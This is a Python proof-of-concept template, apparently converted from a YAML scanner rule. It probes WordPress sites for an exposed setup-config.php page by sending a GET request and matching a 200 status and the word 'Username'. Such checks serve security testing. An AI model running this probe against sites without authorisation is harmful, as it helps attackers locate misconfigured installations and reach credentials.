# -*- coding: utf-8 -*-
# POC: Wordpress Configuration Disclosure  [severity: high]
# 源文件: 38 - T3.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'Wordpress-Config-Disclosure',
 'info': {'name': 'Wordpress Configuration Disclosure',
          'description': 'Attacker can view the config file which contains the username and '
                         'password',
          'author': 'Hacktify Cyber Security (@hacktifycs)',
          'severity': 'high',
          'tags': 'wordpress,wp-admin,sde',
          'reference': '- null\n'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/wp-admin/setup-config.php?step=1'],
               'cookie-reuse': True,
               'matchers-condition': 'and',
               'matchers': [{'type': 'status', 'status': [200]},
                            {'type': 'regex', 'regex': ['Username'], 'part': 'body'}]}]}
